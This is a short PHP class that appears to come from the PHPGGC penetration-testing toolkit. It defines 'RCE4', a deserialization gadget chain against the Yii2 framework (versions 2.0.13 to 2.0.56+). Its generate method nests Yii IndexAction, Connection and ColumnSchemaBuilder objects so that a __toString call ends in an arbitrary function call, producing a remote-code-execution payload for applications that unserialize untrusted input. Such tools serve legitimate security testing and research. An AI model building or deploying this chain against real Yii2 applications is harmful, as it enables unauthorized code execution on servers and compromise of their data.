<?php

namespace GadgetChain\Yii2;

class RCE4 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '2.0.13 <= 2.0.56+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';

    public function generate(array $parameters)
    {
        $action = new \yii\rest\IndexAction($parameters['function'], $parameters['parameter']);
        $connection = new \yii\db\Connection([$action, 'run']);

        return new \yii\db\mysql\ColumnSchemaBuilder($connection);
    }
}
